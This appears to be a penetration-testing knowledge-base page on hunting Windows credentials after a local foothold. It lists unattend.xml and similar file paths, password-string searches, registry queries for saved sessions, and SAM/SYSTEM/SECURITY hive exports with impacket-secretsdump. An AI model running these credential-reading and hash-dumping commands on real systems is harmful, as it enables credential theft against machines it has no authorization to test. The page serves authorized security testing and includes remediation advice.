---
description: Search for Windows credentials stored in deployment, answer, and configuration files.
icon: file-lines
tags:
  - windows-credentials
  - unattend-xml
  - autounattend-xml
  - credential-discovery
layout:
  tags:
    visible: false
---

# Credentials in Windows Files

Windows systems may retain credentials in deployment, answer, or configuration files. These files are especially valuable after gaining a limited local foothold.

## Files to Check

```text
C:/Windows/Panther/unattend.xml
C:/Windows/Panther/Autounattend.xml
C:/Windows/System32/Sysprep/sysprep.inf
C:/Windows/System32/Sysprep/sysprep.xml
C:/inetpub/wwwroot/web.config
C:/Users/*/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt
```

If a password is stored in plaintext, it may be reusable. If the `plaintext` attribute is `false`, treat the value as encoded or encrypted and analyze it separately.

<figure><img src="../../.gitbook/assets/image (2922).png" alt="Windows deployment file containing credential material"><figcaption></figcaption></figure>

## Key Points

* Check Windows deployment files early during local enumeration.
* Validate whether a discovered password is plaintext, encoded, encrypted, or stale.
* Remediate by removing answer files after installation and avoiding persistent secrets in deployment artifacts.

## Useful Searches

Search predictable locations first, then widen the scope if the host is small enough.

```cmd
dir /s /b C:\*unattend* C:\*sysprep* C:\*web.config* 2>nul
findstr /si /m "password passwd pwd username user= connectionString" C:\Users\*.txt C:\Users\*.ini C:\Users\*.config 2>nul
```

```powershell
Get-ChildItem C:\Users -Recurse -Force -Include *.txt,*.ini,*.config,*.xml,*.kdbx -ErrorAction SilentlyContinue |
  Select-String -Pattern 'password|passwd|pwd|connectionString|apikey|secret'
```

## Registry and Saved Sessions

Registry checks are useful when applications store profiles, recent hosts, or old credentials.

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s
cmdkey /list
```

## Offline Hash Sources

If you have privileges such as `SeBackupPrivilege` or local administrator access, export hives and analyze them offline instead of reading locked files directly.

```cmd
reg save HKLM\SAM C:\Temp\sam.save
reg save HKLM\SYSTEM C:\Temp\system.save
reg save HKLM\SECURITY C:\Temp\security.save
```

```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

## Automated Helpers

Use tools to catch what manual searches miss, but review the output manually before acting on it.

```powershell
.\winPEASx64.exe quiet cmd fast
.\PrivescCheck.ps1
```
